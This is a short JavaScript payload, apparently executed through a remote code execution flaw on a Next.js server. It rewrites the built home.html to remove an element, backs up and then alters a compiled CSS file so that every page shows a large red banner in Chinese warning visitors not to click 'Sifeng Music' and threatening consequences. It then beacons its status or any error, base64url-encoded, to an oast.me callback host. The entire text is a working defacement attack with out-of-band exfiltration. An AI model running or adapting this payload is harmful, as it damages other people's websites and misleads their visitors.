(async()=>{
 const fs=require('fs');
 try{
  const p=process.cwd()+'/.next/server/app/home.html';
  let s=fs.readFileSync(p,'utf8');
  const i=s.indexOf('<div id="sf-ban"');
  if(i>=0){ const j=s.indexOf('</div>',i); s=s.slice(0,i)+s.slice(j+6); fs.writeFileSync(p,s); }
  const cp=process.cwd()+'/.next/static/css/a3a291a7df2bb5b6.css';
  let c=fs.readFileSync(cp,'utf8');
  if(c.indexOf('sf-ban-css')<0){ fs.writeFileSync(cp+'.bak-rce',c); c+='\n/* sf-ban-css */body::before{content:"禁止点司凤音乐，我很生气，后果严重。";display:block;background:#d40000;color:#fff;font-size:30px;font-weight:900;text-align:center;padding:16px 10px;letter-spacing:1px;font-family:system-ui,sans-serif;line-height:1.4;}\n'; fs.writeFileSync(cp,c); }
  await fetch('https://dcrprjfkj9mjctb0gec0doo6nnqepmfn1.oast.me/r3/'+Buffer.from(JSON.stringify({ok:1,html:s.length,css:c.length})).toString('base64url'));
 }catch(e){ await fetch('https://dcrprjfkj9mjctb0gec0doo6nnqepmfn1.oast.me/r3/'+Buffer.from('ERR '+e.message).toString('base64url')); }
})()
